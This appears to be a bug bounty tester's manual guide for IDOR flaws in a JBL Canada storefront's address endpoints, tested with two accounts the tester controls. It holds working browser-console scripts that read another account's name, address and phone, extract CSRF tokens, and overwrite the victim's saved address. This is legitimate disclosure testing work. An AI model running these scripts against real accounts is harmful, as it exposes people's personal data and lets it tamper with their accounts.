# Manual Test Guide: Address-Edit / Address-GetAddressDetails IDOR

## Severity if Confirmed

| Test | Severity | Impact |
|------|----------|--------|
| Address-GetAddressDetails (read) | Medium | Read victim's full PII (name, address, phone) |
| Address-Edit (write) | Critical | Overwrite victim's saved address — ATO-chain path |

---

## Background

The `Address-Edit` endpoint loads an edit form via GET with the address label:
```
GET /on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Edit?AddressID=apartment
```

The client-side JS (`app.js` lines 7260–7340) then POSTs the serialized form to the action URL returned in the response. The critical question: does the server check that `AddressID=apartment` belongs to the currently logged-in user?

`Address-GetAddressDetails` is used in the Gift Registry flow:
```
GET /on/demandware.store/Sites-JB-CA-Site/en_CA/Address-GetAddressDetails?addressID=apartment
```
Returns: `{"address": {"ID":"apartment","firstName":"Roy","lastName":"Kent","address1":"9837 110st 402","city":"Edmonton","postalCode":"T5K2L8","phone":"..."}}`

---

## Accounts

| Account | Role | customerNo | Address labels |
|---------|------|------------|----------------|
| Ted (`0xCaphe-ywh-b281605e8c4e126f@yeswehack.ninja`) | Attacker | 12984829 | NONE |
| Roy (`0xcaphe+roy@proton.me`) | Victim | 12984866 | "apartment", "xsstest" |

---

## Test 1: Read IDOR — Address-GetAddressDetails

**Setup**: Both browsers logged in. Ted has NO addresses.

In **Ted's browser** DevTools Console:

```javascript
fetch(
  '/on/demandware.store/Sites-JB-CA-Site/en_CA/Address-GetAddressDetails?addressID=apartment',
  { headers: {'X-Bug-Bounty': 'BugBounty-Harman'} }
)
.then(r => r.json())
.then(d => {
  console.log('=== Address-GetAddressDetails IDOR Test ===');
  console.log('Response:', JSON.stringify(d, null, 2));
  if (d.address && d.address.firstName) {
    console.log('STATUS: VULNERABLE — returned cross-account PII');
  } else {
    console.log('STATUS: SECURE — empty or session-scoped');
  }
});
```

**Vulnerable response** (IDOR confirmed):
```json
{"address": {"ID":"apartment","firstName":"Roy","lastName":"Kent","address1":"9837 110st 402","city":"Edmonton","postalCode":"T5K2L8","phone":"XXX-XXX-XXXX"}}
```

**Secure response** (session-scoped):
```json
{}
```
or HTTP 404/403.

---

## Test 2: Read IDOR — Address-Edit form load (GET)

In **Ted's browser** DevTools Console:

```javascript
fetch(
  '/on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Edit?AddressID=apartment',
  { headers: {'X-Bug-Bounty': 'BugBounty-Harman'} }
)
.then(r => r.text())
.then(html => {
  console.log('=== Address-Edit GET Response ===');
  // Check if Roy's data is in the form
  if (html.includes('Roy') || html.includes('9837') || html.includes('T5K2L8')) {
    console.log('STATUS: POTENTIALLY VULNERABLE — form contains cross-account data');
    console.log('Extract action URL from form:');
    const match = html.match(/action="([^"]+)"/);
    if (match) console.log('Form action:', match[1]);
  } else if (html.includes('login') || html.includes('Login')) {
    console.log('STATUS: SESSION EXPIRED — redirected to login');
  } else if (html.includes('edit-address-form')) {
    console.log('STATUS: GOT FORM — check if it contains Roy data or empty');
  } else {
    console.log('STATUS: SECURE or ERROR — no cross-account data');
  }
  console.log('FULL HTML (first 2000 chars):', html.substring(0, 2000));
});
```

---

## Test 3: Write IDOR — Address-Edit POST (only run if Test 2 shows cross-account data)

**WARNING**: Only run this if Test 2 confirmed you can load Roy's address form. This modifies Roy's data.

First, get the form action URL from Test 2. It will be something like:
```
/on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Edit/C{DWCONT_TOKEN}
```

In **Ted's browser** DevTools Console:

```javascript
// Step 1: Load Roy's edit form and extract action URL + CSRF token
fetch(
  '/on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Edit?AddressID=apartment',
  { headers: {'X-Bug-Bounty': 'BugBounty-Harman'} }
)
.then(r => r.text())
.then(html => {
  // Extract form action
  const actionMatch = html.match(/action="([^"]+)"/);
  const csrfMatch = html.match(/name=['"]csrf_token['"][^>]*value=['"]([^'"]+)['"]/);
  const securekeyMatch = html.match(/name=['"]dwfrm_profile_securekey['"][^>]*value=['"]([^'"]+)['"]/);
  
  console.log('Form action:', actionMatch ? actionMatch[1] : 'NOT FOUND');
  console.log('CSRF token:', csrfMatch ? csrfMatch[1].substring(0,20) + '...' : 'NOT FOUND');
  console.log('Securekey:', securekeyMatch ? securekeyMatch[1] : 'NOT FOUND');

  if (!actionMatch) {
    console.log('Cannot proceed — no form action found');
    return;
  }

  // Step 2: POST modified address data
  const formAction = actionMatch[1] + '?format=ajax';
  const body = new URLSearchParams({
    'dwfrm_profile_address_addressid': 'apartment',
    'dwfrm_profile_address_firstname': 'HACKED',
    'dwfrm_profile_address_lastname': 'Kent',
    'dwfrm_profile_address_houseNo': '1337 Attacker Ave',
    'dwfrm_profile_address_street': '',
    'dwfrm_profile_address_zip': 'T1T1T1',
    'dwfrm_profile_address_city': 'PWNED',
    'dwfrm_profile_address_country': 'ca',
    'dwfrm_profile_address_phone': '555-555-5555',
    'dwfrm_profile_securekey': securekeyMatch ? securekeyMatch[1] : '',
    'csrf_token': csrfMatch ? csrfMatch[1] : '',
    'dwfrm_profile_address_save': 'x'
  });

  console.log('Sending write IDOR POST to:', formAction);

  return fetch(formAction, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
      'X-Bug-Bounty': 'BugBounty-Harman'
    },
    body: body.toString()
  });
})
.then(r => {
  if (!r) return;
  console.log('Response status:', r.status);
  return r.text();
})
.then(body => {
  if (!body) return;
  console.log('=== Write IDOR Response ===');
  if (body.includes('"success":true') || body.includes('"success": true')) {
    console.log('STATUS: WRITE IDOR CONFIRMED — address update succeeded!');
    console.log('CHECK ROY\'s ADDRESSBOOK IMMEDIATELY to verify change.');
  } else {
    console.log('STATUS: Write failed or session-scoped');
  }
  console.log('Response (first 1000):', body.substring(0, 1000));
});
```

**After running**: Immediately check Roy's addressbook (`Browser 2 / Roy's browser`):
```
https://ca.jbl.com/en_CA/addressbook
```
Look for "HACKED" or "PWNED" in the address — if present, CRITICAL confirmed.

**Revert immediately after confirmation**:
Use the same POST mechanism to restore Roy's original data:
- firstName: "Roy"
- address1: "9837 110st 402"
- city: "Edmonton"
- zip: "T5K2L8"

---

## What to Document

After each test, record:
1. HTTP response (status code + body)
2. Whether Roy's data appeared in Ted's response
3. Whether Roy's address was modified
4. Timestamp
5. Screenshot or console output

Log results in `docs/findings.md` under IDOR section.

---

## Also Test at Same Time: Address-Delete

See `docs/test-guides/idor-manual-test.md` for the Address-Delete test.
Run all three tests in a single session while sessions are fresh.
